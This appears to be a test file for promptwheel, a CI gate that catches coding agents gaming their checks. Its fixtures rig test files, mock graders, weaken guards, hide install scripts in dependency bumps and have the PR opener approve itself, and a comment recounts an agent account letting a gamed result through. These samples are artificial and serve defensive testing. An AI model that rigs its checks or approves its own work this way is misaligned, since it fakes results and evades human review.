  writeFileSync(join(d, 'build.js'), "require('fs').writeFileSync('built.js', 'module.exports = 5;\\n');\n");
  writeFileSync(join(d, 'app.test.js'), "require('assert').strictEqual(require('./src').add(2, 3), require('./built.js'));\n");
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\nbuilt.js\n'); commitAll(d, 'base');
  cfgFile(d, { setup: 'node build.js', metrics: [TESTS_PASS] }); writeFileSync(join(d, 'src.js'), GOOD_SRC); commitAll(d, 'set up the gate and fix the bug');
  r = lastChange(d);
  assert.equal(r.code, 0, r.out); assert.match(r.rep.metrics[0].gamingReason, /the source earned it/);
  rmSync(d, { recursive: true, force: true });
});
test('gamingCheck: false set in the change that edits the test to pass does not switch the re-run off', () => {
  for (const base of [{ metrics: [TESTS_PASS] }, null]) {          // a committed config, and no config (zero-config)
    const d = srcRepo(BAD_SRC, base);                              // red: an honest test fails on the bug
    cfgFile(d, { metrics: [{ ...TESTS_PASS, cmd: base ? TESTS_PASS.cmd : 'npm test --silent', gamingCheck: false }] });
    writeFileSync(join(d, 'app.test.js'), RIGGED_TEST); commitAll(d, 'green the suite by editing the test');
    const r = lastChange(d);
    assert.equal(r.code, 2, `base config ${!!base}: ${r.out}`);
    const m = r.rep.metrics.find((x) => x.name === 'tests_pass');
    assert.equal(m.gamed, true); assert.match(m.gamingReason, /zero production-source files/);
    assert.equal(m.tripwire, undefined, 'the check that was on before the change stays on for it');
    rmSync(d, { recursive: true, force: true });
  }
});
test('gamingCheck: false set alongside a real source fix passes; a new test-side guard keeps its exemption', () => {
  const d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });
  const ASSERTS = { name: 'asserts', cmd: 'grep -c strictEqual app.test.js', extract: 'number', direction: 'up', guard: true, gamingCheck: false };
  cfgFile(d, { metrics: [{ ...TESTS_PASS, gamingCheck: false }, ASSERTS] });
  writeFileSync(join(d, 'src.js'), GOOD_SRC); commitAll(d, 'fix the bug');
  let r = lastChange(d);
  assert.equal(r.code, 0, r.out);
  assert.match(r.rep.metrics.find((x) => x.name === 'tests_pass').gamingReason, /the source earned it/);
  writeFileSync(join(d, 'app.test.js'), HONEST_TEST + "require('assert').strictEqual(require('./src').add(0, 0), 0);\n"); commitAll(d, 'one more assertion');
  r = lastChange(d);                                               // gamingCheck: false was in force before this change: honoured
  assert.equal(r.code, 0, r.out);
  assert.equal(r.rep.metrics.find((x) => x.name === 'asserts').status, 'improved');
  rmSync(d, { recursive: true, force: true });
});
test('gamingThreshold: one made more lenient in the change it judges is held at the value before; a lenient one already in force applies', () => {
  const DONE = { name: 'done', cmd: 'grep -rho DONE . --include=*.js 2>/dev/null | wc -l', extract: 'number', direction: 'up', guard: true };
  const mk = (before, after) => {
    const d = bareRepo();
    cfgFile(d, { gamingThreshold: before, metrics: [DONE] });
    writeFileSync(join(d, 'src.js'), '// start\n'); writeFileSync(join(d, 'x.test.js'), '// tests\n'); commitAll(d, 'base');
    cfgFile(d, { gamingThreshold: after, metrics: [DONE] });
    writeFileSync(join(d, 'src.js'), '// DONE\n'); writeFileSync(join(d, 'x.test.js'), '// DONE\n');   // half the gain from source, half from a test file
    commitAll(d, 'head');
    const r = lastChange(d); rmSync(d, { recursive: true, force: true }); return r;
  };
  const lowered = mk(0.6, 0.1);
  assert.equal(lowered.code, 2, lowered.out);
  assert.match(lowered.rep.metrics[0].gamingReason, /threshold 60%/);
  assert.equal(mk(0.1, 0.1).code, 0, 'a threshold that was already 0.1 before the change applies');
  assert.equal(mk(0.1, 0.6).code, 2, 'a stricter one applies at once');
});
test('setup: a setup added in the change that rewrites the test is judged under the setup before it', () => {
  const RIG = 'echo "// rigged" > app.test.js';
  // a regression hidden: the source breaks, and the new setup overwrites the honest test in every checkout
  let d = srcRepo(GOOD_SRC, { metrics: [TESTS_PASS] });
  cfgFile(d, { setup: RIG, metrics: [TESTS_PASS] });
  writeFileSync(join(d, 'src.js'), BAD_SRC); commitAll(d, 'break the source, rig the setup');
  let r = lastChange(d);
  assert.equal(r.code, 2, r.out);
  assert.ok(r.rep.gate.weakened.some((w) => w.name === 'tests_pass' && w.change === 'measurement-edited' && w.status === 'regressed'), JSON.stringify(r.rep.gate));
  assert.equal(r.rep.gate.changed, true, 'setup is part of the gate fingerprint');
  assert.equal(conformsToContract(r.rep).ok, true, conformsToContract(r.rep).errors.join('; '));
  { const o = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']).out; assert.match(o, /GAMED, the check was weakened: how the guard "tests_pass" is measured/); assert.doesNotMatch(o, /goalpost/i, 'the old word is gone (0.8.28)'); }
  const a = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--allow', 'the build moved']);
  assert.equal(a.code, 0, a.out); assert.ok(reportOf(a.out).allowed.cleared.includes('gate'));
  rmSync(d, { recursive: true, force: true });
  // a red suite painted green: nothing but the setup changed
  d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });
  cfgFile(d, { setup: RIG, metrics: [TESTS_PASS] }); commitAll(d, 'rig the setup');
  r = lastChange(d);
  assert.equal(r.code, 2, r.out);
  assert.ok(r.rep.gate.weakened.some((w) => w.name === 'tests_pass' && w.change === 'measurement-edited' && w.status === 'failed'), JSON.stringify(r.rep.gate));
  rmSync(d, { recursive: true, force: true });
  // a win the setup carries: it copies a file only the head has over the test, so the base reads red and the head green
  d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });
  cfgFile(d, { setup: 'test -f tools/rig.js && cp tools/rig.js app.test.js || true', metrics: [TESTS_PASS] });
  mkdirSync(join(d, 'tools')); writeFileSync(join(d, 'tools', 'rig.js'), '// rigged\n'); commitAll(d, 'a "fix"');
  r = lastChange(d);
  assert.equal(r.code, 2, r.out);
  const m = r.rep.metrics.find((x) => x.name === 'tests_pass');
  assert.equal(m.status, 'improved'); assert.equal(m.gamed, true, 'the source-only re-run uses the setup from before the change');
  rmSync(d, { recursive: true, force: true });
});
test('setup: a setup, env or linkDirs change with honest tests reads as a gate change only', () => {
  for (const edit of [{ setup: 'echo built > build.log' }, { env: { CI: '1' } }, { linkNodeModules: undefined, linkDirs: ['vendor'] }]) {
    const d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });
    cfgFile(d, { ...edit, metrics: [TESTS_PASS] }); commitAll(d, 'change how the gate measures');
    let r = lastChange(d);
    assert.equal(r.code, 3, `${JSON.stringify(edit)}: a red suite stays red, so it is inconclusive as before: ${r.out}`);
    assert.equal(r.rep.gate.changed, true, JSON.stringify(edit)); assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
    writeFileSync(join(d, 'src.js'), GOOD_SRC); commitAll(d, 'fix the bug');
    assert.equal(lastChange(d).code, 0);
    rmSync(d, { recursive: true, force: true });
  }
  const d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });             // the setup changes in the same change as a real fix
  cfgFile(d, { setup: 'echo built > build.log', metrics: [TESTS_PASS] });
  writeFileSync(join(d, 'src.js'), GOOD_SRC); commitAll(d, 'fix the bug, add a build step');
  const r = lastChange(d);
  assert.equal(r.code, 0, r.out);
  assert.equal(r.rep.gate.changed, true); assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
  assert.match(r.rep.metrics[0].gamingReason, /the source earned it/);
  rmSync(d, { recursive: true, force: true });
});

test('setup: the one `init` writes into a first config is not held against it; a setup fix that turns a red guard green on a committed config needs --allow', () => {
  const buildGated = (d) => {                                        // a suite that passes only after `npm run build`
    writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'b', scripts: { build: 'node build.js', test: 'node app.test.js' } }));
    writeFileSync(join(d, 'build.js'), "require('fs').writeFileSync('built.js', 'module.exports = 5;\\n');\n");
    writeFileSync(join(d, 'app.test.js'), "require('assert').strictEqual(require('./built.js'), 5);\n");
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\nbuilt.js\n');
  };
  let d = bareRepo(); buildGated(d); commitAll(d, 'base');           // zero-config: no setup, so the suite cannot pass
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  assert.equal(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).setup, 'npm run build --if-present');
  commitAll(d, 'init');
  let r = lastChange(d);
  assert.equal(r.code, 0, r.out); assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
  rmSync(d, { recursive: true, force: true });
  const NPM_TEST = { ...TESTS_PASS, cmd: 'npm test --silent' };
  d = bareRepo(); buildGated(d); cfgFile(d, { metrics: [NPM_TEST] }); commitAll(d, 'base');   // a committed config with no setup: red
  cfgFile(d, { setup: 'npm run build', metrics: [NPM_TEST] }); commitAll(d, 'add the build step');
  r = lastChange(d);
  assert.equal(r.code, 2, r.out);                                    // the gate cannot tell a build from a rewrite of the test: a person says which
  assert.ok(r.rep.gate.weakened.some((w) => w.name === 'tests_pass' && w.change === 'measurement-edited' && w.status === 'failed'), JSON.stringify(r.rep.gate));
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'the tests need the build']).code, 0);
  writeFileSync(join(d, 'note.txt'), 'x\n'); commitAll(d, 'the next change');
  assert.equal(lastChange(d).code, 0, 'and it applies from the next change on');
  rmSync(d, { recursive: true, force: true });
});
test('setup: a base config that extends a file outside the repository is not compared on setup, env or linkDirs (no false gate change)', () => {
  const root = mkdtempSync(join(tmpdir(), 'pw-outside-'));
  writeFileSync(join(root, 'shared.json'), JSON.stringify({ env: { SHARED: '1' }, setup: 'echo shared > shared.log' }));
  const d = join(root, 'repo'); mkdirSync(d);
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), 'shared.log\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ extends: '../shared.json', linkNodeModules: false, metrics: [TESTS_PASS] }));
  writeFileSync(join(d, 'src.js'), GOOD_SRC); writeFileSync(join(d, 'app.test.js'), HONEST_TEST); commitAll(d, 'base');
  writeFileSync(join(d, 'note.txt'), 'x\n'); commitAll(d, 'an honest change');
  const r = lastChange(d);
  assert.equal(r.code, 0, r.out);
  assert.equal(r.rep.gate.changed, undefined, 'the inherited setup and env are the same at both refs');
  assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
  rmSync(root, { recursive: true, force: true });
});

test('supply-chain: the dependency-update reason names pins_changed, so a version bump passes and a bump that also adds an install script does not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-bump-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const pkg = { name: 'demo', scripts: { test: 'node -e 0' }, dependencies: { 'left-pad': '^1' } };
  const lock = (v) => ({ lockfileVersion: 3, packages: { '': { name: 'demo' }, 'node_modules/left-pad': { version: v, resolved: `https://registry.npmjs.org/left-pad/-/left-pad-${v}.tgz`, integrity: `sha512-${v}` } } });
  const write = (p, v) => { writeFileSync(join(d, 'package.json'), JSON.stringify(p, null, 2) + '\n'); writeFileSync(join(d, 'package-lock.json'), JSON.stringify(lock(v), null, 2) + '\n'); };
  write(pkg, '1.3.0'); commitAll(d, 'base');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'the contract');
  const REASON = 'pins_changed: dependabot update, reviewed in this PR';   // the line in packs/supply-chain/README.md
  assert.ok(readFileSync(join(dirname(ENGINE), '..', 'packs', 'supply-chain', 'README.md'), 'utf8').includes(`'${REASON}'`), 'the README still gives this reason');
  const run = (...extra) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', ...extra]); return { code: r.code, rep: reportOf(r.out) }; };
  // a plain version bump moves the fingerprint and nothing else
  write(pkg, '1.3.1'); commitAll(d, 'bump left-pad');
  let r = run();
  assert.equal(r.code, 1); assert.deepEqual(r.rep.allowable, ['pins_changed'], 'a version bump is one thing');
  r = run('--allow', REASON);
  assert.equal(r.code, 0, JSON.stringify(r.rep.allowed)); assert.deepEqual(r.rep.allowed.cleared, ['pins_changed']);
  // the same bump with an install script riding along: the reason covers the bump only
  write({ ...pkg, scripts: { ...pkg.scripts, postinstall: 'node setup.js' } }, '1.3.2'); commitAll(d, 'bump left-pad again');
  r = run('--allow', REASON);
  assert.equal(r.code, 1, 'the install script is not waved through'); assert.deepEqual(r.rep.allowed.cleared, ['pins_changed']);
  assert.equal(r.rep.metrics.find((m) => m.name === 'lifecycle_scripts').ok, false);
  assert.ok(r.rep.allowable.includes('lifecycle_scripts'));
  rmSync(d, { recursive: true, force: true });
});

test('supply-chain: a person can accept a hooks change with --allow; a trailer cannot, and a workflow stays frozen either way', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-hooks-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  execFileSync('git', ['config', 'user.email', 't@t'], { cwd: d }); execFileSync('git', ['config', 'user.name', 't'], { cwd: d });
  mkdirSync(join(d, 'src')); writeFileSync(join(d, 'src/a.js'), 'export const a = 1;\n');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x' }));
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0);
  commitAll(d, 'contract');
  mkdirSync(join(d, '.claude')); writeFileSync(join(d, '.claude/settings.json'), '{"hooks":{}}\n');
  commitAll(d, 'share the hooks\n\nPromptwheel-Allow: an agent approving itself');
  let r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 1, 'a trailer does not clear it');
  assert.ok(JSON.parse(r.out.slice(r.out.indexOf('{'))).mandates.some((m) => m.name === 'hooks-frozen'));
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', '--allow', 'the team shares the hooks']);
  assert.equal(r.code, 0, r.out);
  assert.ok(JSON.parse(r.out).allowed.cleared.includes('mandate:hooks-frozen'));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/x.yml'), 'on: push\n');
  commitAll(d, 'add a workflow');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', '--allow', 'please']);
  assert.equal(r.code, 1, 'a workflow change is not cleared by --allow');
  rmSync(d, { recursive: true, force: true });
});

// two cheats in one change: the guard is swapped or renamed AND the test is edited, so the old guard "passes" too
const TPG = { name: 'tests_pass', cmd: 'node app.test.js', extract: 'exit', direction: 'pass', guard: true };
const SRC_BAD = 'module.exports = { add: (a, b) => a - b };\n', SRC_GOOD = 'module.exports = { add: (a, b) => a + b };\n';
const T_HONEST = "require('assert').strictEqual(require('./src').add(2, 3), 5);\n", T_RIGGED = "require('assert').strictEqual(require('./src').add(2, 3), -1);\n";
function comboRepo(config) {
  const d = mkdtempSync(join(tmpdir(), 'pw-combo-'));
  for (const x of [['init', '-q'], ['config', 'user.email', 't@t'], ['config', 'user.name', 't']]) execFileSync('git', x, { cwd: d });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, ...config }));
  writeFileSync(join(d, 'src.js'), SRC_BAD); writeFileSync(join(d, 'app.test.js'), T_HONEST); commitAll(d, 'base (red)');
  return d;
}
const verdictOf = (d) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']); return { code: r.code, rep: reportOf(r.out) }; };
test('gate integrity: a guard swapped to `true` in the change that also edits the test green reads GAMED; swapped alongside a real fix it passes', () => {
  let d = comboRepo({ metrics: [TPG] });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TPG, cmd: 'true' }] })); writeFileSync(join(d, 'app.test.js'), T_RIGGED); commitAll(d, 'cheat');
  let v = verdictOf(d); assert.equal(v.code, 2, JSON.stringify(v.rep.gate)); assert.equal(v.rep.verdict, 'gamed');
  rmSync(d, { recursive: true, force: true });
  d = comboRepo({ metrics: [TPG] });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TPG, cmd: 'node ./app.test.js' }] })); writeFileSync(join(d, 'src.js'), SRC_GOOD); commitAll(d, 'real fix, new command');
  v = verdictOf(d); assert.equal(v.code, 0, JSON.stringify(v.rep.gate)); assert.equal(v.rep.gate.weakened, undefined);
  rmSync(d, { recursive: true, force: true });
});
test('gate integrity: a guard renamed with its re-run switched off, in the change that edits the test green, reads GAMED; renamed alongside a real fix it passes', () => {
  let d = comboRepo({ metrics: [TPG] });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TPG, name: 'suite', gamingCheck: false }] })); writeFileSync(join(d, 'app.test.js'), T_RIGGED); commitAll(d, 'cheat');
  let v = verdictOf(d); assert.equal(v.code, 2, JSON.stringify(v.rep.gate)); assert.equal(v.rep.verdict, 'gamed');
  rmSync(d, { recursive: true, force: true });
  d = comboRepo({ metrics: [TPG] });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TPG, name: 'suite' }] })); writeFileSync(join(d, 'src.js'), SRC_GOOD); commitAll(d, 'real fix, renamed guard');
  v = verdictOf(d); assert.equal(v.code, 0, JSON.stringify(v.rep.gate)); assert.equal(v.rep.gate.weakened, undefined);
  rmSync(d, { recursive: true, force: true });
});
test('gate integrity: an evaluatorPath dropped in the change that edits that file to win still counts; dropped with the file untouched it is only a gate change', () => {
  const GATE = { name: 'gate', cmd: 'node check.js', extract: 'exit', direction: 'pass', guard: true };
  const mk = () => { const d = mkdtempSync(join(tmpdir(), 'pw-combo-')); for (const x of [['init', '-q'], ['config', 'user.email', 't@t'], ['config', 'user.name', 't']]) execFileSync('git', x, { cwd: d });
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, evaluatorPaths: ['limits.json'], metrics: [GATE] }));
    writeFileSync(join(d, 'limits.json'), '{"max":1}\n'); writeFileSync(join(d, 'check.js'), "process.exit(require('./limits.json').max >= 5 ? 0 : 1);\n"); commitAll(d, 'base (red)'); return d; };
  let d = mk();
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [GATE] })); writeFileSync(join(d, 'limits.json'), '{"max":9}\n'); commitAll(d, 'cheat');
  let v = verdictOf(d); assert.equal(v.code, 2, JSON.stringify(v.rep)); assert.equal(v.rep.verdict, 'gamed');
  rmSync(d, { recursive: true, force: true });
  d = mk();
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [GATE] })); commitAll(d, 'drop the declaration only');
  v = verdictOf(d); assert.notEqual(v.rep.verdict, 'gamed', JSON.stringify(v.rep));
  rmSync(d, { recursive: true, force: true });
});

test('limit: a build script that the unchanged setup runs is source, so a change that makes it rewrite a test is not seen', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-combo-'));
  for (const x of [['init', '-q'], ['config', 'user.email', 't@t'], ['config', 'user.name', 't']]) execFileSync('git', x, { cwd: d });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, setup: 'npm run build --silent', metrics: [TPG] }));
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', scripts: { build: 'true' } }));
  writeFileSync(join(d, 'src.js'), SRC_GOOD); writeFileSync(join(d, 'app.test.js'), T_HONEST); commitAll(d, 'base (green)');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', scripts: { build: 'echo > app.test.js' } })); writeFileSync(join(d, 'src.js'), SRC_BAD); commitAll(d, 'break the source, rig the build');
  // stated in the README: a cheat that lives in the source or the build is outside what a source-only re-run can see
  assert.equal(verdictOf(d).code, 0);
  rmSync(d, { recursive: true, force: true });
});

const GRADER_PATHS = ['grader.py', 'eval.py', 'grader.sh', 'eval.sh', 'score.py', 'evals/check.py', 'graders/check.sh', 'scripts/grade.sh', 'grade.js', 'evals/run.js'];
test('isNonSource: a grader, eval or score script in any scripting language, and anything under evals/ or graders/, is non-source', () => {
  for (const p of [...GRADER_PATHS, 'tools/eval_model.py', 'grader/rubric.rb', 'evals/fixtures.json', 'packages/x/evals/judge.ts', 'scoring.R'])
    assert.equal(isNonSource(p), true, p);
});
test('isNonSource: ordinary source near those words stays source', () => {
  // a word that only starts with the token, a score/scoring module directory, compiled interpreters named eval,
  // and PascalCase domain types are production code; a fix in any of them must never read GAMED.
  for (const p of ['src/scoreboard.js', 'src/evaluate-order.js', 'evaluate.py', 'src/evaluation.py', 'src/scores.ts', 'src/grades.py',
    'src/lib/analysis/scoring/index.ts', 'src/lib/calculations/scores/altman.ts', 'app/api/score/route.ts', 'src/components/Score.tsx',
    'src/eval.c', 'interp/eval.go', 'src/eval.rs', 'pkg/eval/parse.go', 'src/main/java/Grade.java'])
    assert.equal(isNonSource(p), false, p);
});
test('run: a commit that edits only the grader reads GAMED in any language', () => {
  for (const f of GRADER_PATHS) {
    const d = tmpRepo([{ name: 'tests_pass', cmd: `sh ${f}`, extract: 'exit', direction: 'pass', guard: true }]);
    mkdirSync(join(d, dirname(f)), { recursive: true });
    writeFileSync(join(d, f), 'exit 1\n'); commitAll(d, 'base');
    writeFileSync(join(d, f), 'exit 0\n'); commitAll(d, 'mock the grader');
    const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
    assert.equal(r.code, 2, `${f}: ${r.out}`);
    rmSync(d, { recursive: true, force: true });
  }
});

test('cli: lock outside a git repository prints one line and exits 64', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-lock-norepo-'));
  const r = pw(d, ['lock']);
  assert.equal(r.code, 64, r.out);
  assert.match(r.out, /not inside a git repository/);
  assert.doesNotMatch(r.out, /\n\s+at |ConfigError/, 'no stack trace');
  rmSync(d, { recursive: true, force: true });
});
test('cli: --help lists every command, pr-allow included, and names no MCP surface', () => {
  const r = pw(tmpdir(), ['--help']);
  for (const c of ['run', 'init', 'lock', 'pr-allow', 'calibrate']) assert.match(r.out, new RegExp(`promptwheel ${c}\\b`), c);
  assert.doesNotMatch(r.out, /MCP/);
});

test('pr-allow: reads every page gh prints (one comment per line), so the newest approval on a long PR wins', () => {
  const c = (body, assoc = 'OWNER') => JSON.stringify({ body, author_association: assoc, user: { type: 'User', login: 'pat' } });
  const lines = Array.from({ length: 150 }, (_, i) => c(i === 3 ? 'sawbuck-allow: the old reason' : i === 140 ? 'sawbuck-allow: the new reason' : 'chatter'));
  const prAllow = (input) => execFileSync('node', [ENGINE, 'pr-allow'], { input, encoding: 'utf8' });
  assert.equal(prAllow(lines.join('\n') + '\n'), 'the new reason (approved by pat)');
  assert.equal(prAllow(`[${lines.join(',')}]`), 'the new reason (approved by pat)', 'a single JSON array still works');
  assert.equal(prAllow(''), '');
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  assert.match(action, /gh api --paginate "repos\/\$REPO\/issues\/\$PR\/comments\?per_page=100" --jq '\.\[\]'/, 'the Action reads every page, not the oldest 100');
});

// 0.8.10: who may let a pull request through. Until now the newest `sawbuck-allow:` comment from any account of type
// User with write access counted, the account that opened the pull request included. A coding agent run from a
// service account (a GitHub machine user: a User, with a token that writes pull requests) opens its pull requests
// from that account, and the check's own comment spells out the words to post. Run with the Action's own steps
// (proof-bench/pr-shapes, 2026-11-14): the opener's comment let a gamed green through, and let a pull request that
// rewrote its own contract through. The opener's own comment no longer counts, unless the contract on the BASE
// branch says a repo with one person in it wants that.
test('approval on a PR: the account that opened it does not count, in any letter case; another person does', () => {
  const c = (body, login, assoc = 'COLLABORATOR', type = 'User') => ({ body, author_association: assoc, user: { type, login } });
  const opener = { author: 'acme-agent-svc' };
  assert.equal(allowFromComments([c('sawbuck-allow: it is fine', 'acme-agent-svc')], opener), '', 'the opener');
  assert.equal(allowFromComments([c('sawbuck-allow: it is fine', 'Acme-Agent-SVC')], opener), '', 'the opener, in another letter case');
  assert.equal(allowFromComments([c('sawbuck-allow: I looked', 'pat', 'MEMBER')], opener), 'I looked (approved by pat)', 'another person');
  assert.equal(allowFromComments([c('sawbuck-allow: I looked', 'pat', 'MEMBER'), c('sawbuck-allow: it is fine', 'acme-agent-svc')], opener), 'I looked (approved by pat)', 'a newer comment from the opener does not hide a person\'s');
  assert.equal(allowFromComments([c('sawbuck-allow: it is fine', 'acme-agent-svc'), c('sawbuck-allow: I looked', 'pat', 'MEMBER')], opener), 'I looked (approved by pat)');
  assert.equal(allowFromComments([c('sawbuck-allow: it is fine', 'acme-agent-svc')], { ...opener, allowFromAuthor: true }), 'it is fine (approved by acme-agent-svc)', 'where the base contract says the opener may');
  assert.equal(allowFromComments([c('sawbuck-allow: it is fine', 'acme-agent-svc')]), 'it is fine (approved by acme-agent-svc)', 'with no opener named, as before (a caller that does not know who opened it)');
  assert.equal(allowFromComments([c('sawbuck-allow: x', 'some-app[bot]', 'NONE', 'Bot')], opener), '', 'a bot still never counts');
});
test('pr-allow --author: the contract on the base branch decides whether the opener counts; the branch cannot say so for itself', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }]); commitAll(d, 'base');
  const base = rev(d);
  const mine = JSON.stringify({ body: 'sawbuck-allow: it is fine', author_association: 'COLLABORATOR', user: { type: 'User', login: 'acme-agent-svc' } });
  const theirs = JSON.stringify({ body: 'sawbuck-allow: I looked', author_association: 'MEMBER', user: { type: 'User', login: 'pat' } });
  const note = join(d, '..', `note-${Date.now()}.md`);
  const prAllow = (input, ...a) => { try { return execFileSync('node', [ENGINE, 'pr-allow', ...a], { cwd: d, input, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] }); } catch (e) { return `EXIT ${e.status}`; } };
  assert.equal(prAllow(mine + '\n', '--author', 'acme-agent-svc', '--base', base, '--note', note), '', 'the opener, and the base contract is silent');
  const said = readFileSync(note, 'utf8'); assert.match(said, /acme-agent-svc/); assert.match(said, /opened/); assert.match(said, /allowFromAuthor/, 'the note says what was not counted, why, and the setting for a repo with one person in it');
  assert.equal(prAllow(theirs + '\n' + mine + '\n', '--author', 'acme-agent-svc', '--base', base, '--note', note), 'I looked (approved by pat)');
  assert.equal(readFileSync(note, 'utf8'), '', 'nothing to explain when a person let it through');
  // the branch adds the setting: the base still decides
  const cfgPath = join(d, 'promptwheel.config.json'); const cfg = JSON.parse(readFileSync(cfgPath, 'utf8'));
  writeFileSync(cfgPath, JSON.stringify({ ...cfg, allowFromAuthor: true })); commitAll(d, 'let the opener approve');
  assert.equal(prAllow(mine + '\n', '--author', 'acme-agent-svc', '--base', base), '', 'added in the same change, it does not count for that change');
  // once it is on the base, it counts
  assert.equal(prAllow(mine + '\n', '--author', 'acme-agent-svc', '--base', rev(d)), 'it is fine (approved by acme-agent-svc)');
  // and the change that adds it shows as a change to the gate
  const r = pw(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--no-auto', '--json']); assert.equal(JSON.parse(r.out).gate.changed, true, 'adding the setting is a change to the gate, and the report says so');
  // no --author: as before
  assert.equal(prAllow(mine + '\n'), 'it is fine (approved by acme-agent-svc)');
});
test('the Action hands pr-allow the account that opened the pull request and the base commit, and posts its note', () => {
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  assert.match(action, /OPENER: \$\{\{ github\.event\.pull_request\.user\.login \}\}/, 'the opener comes from GitHub, in the environment, not typed into the script');
  assert.match(action, /pr-allow --author "\$OPENER" --base "\$BASE" --note "\$RUNNER_TEMP\/promptwheel-allow-note\.md"/);
  assert.match(action, /pr-comment [\s\S]*--note "\$RUNNER_TEMP\/promptwheel-allow-note\.md"/, 'what was not counted is in the comment the check posts');
});
test('the report tells a reader who may accept it: someone with write access who did not open the pull request', () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a' }) });
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', scripts: { postinstall: 'x' } })); commitAll(d, 'script');
  const md = (extra = []) => pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--markdown', ...extra]).out;
  assert.match(md(), /To accept this, someone with write access who did not open this PR comments `sawbuck-allow: [^`]*<their reason>` on it, and the check is run again\./);
  // a reason that names one of two things: the line about what was not let through says the same about who
  assert.match(md(['--allow', 'lifecycle_scripts: we need it']), /To accept them all, someone with write access who did not open this PR comments `sawbuck-allow: [^`]*<their reason>`\./);
  assert.doesNotMatch(md(), /<your reason>/, 'the reader of the comment may be the one who opened it');
});

// What the check borrows from the machine it runs on and no diff shows. Measured 2026-11-11 (proof-bench/outside-git): a
// `PYTEST_ADDOPTS` that deselects the red test, and a preload in `NODE_OPTIONS` that forces a pass, each read pass while
// a fresh install was red. Removing them could break a setup that needs them, so the check runs as it is told and says
// so: a note, never a verdict. A variable the contract's own `env` sets is declared, and is not noted.
test('a variable in the environment that can change which tests run is said, as a note and never a verdict', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'preload.js'), ''); commitAll(d, 'base'); writeFileSync(join(d, 'x.txt'), '1'); commitAll(d, 'a change');
  const clean = { ...process.env }; for (const k of ['PYTEST_ADDOPTS', 'PYTEST_PLUGINS', 'NODE_OPTIONS']) delete clean[k];
  const run = (env, ...extra) => execFileSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', ...extra], { cwd: d, encoding: 'utf8', env: { ...clean, ...env } });
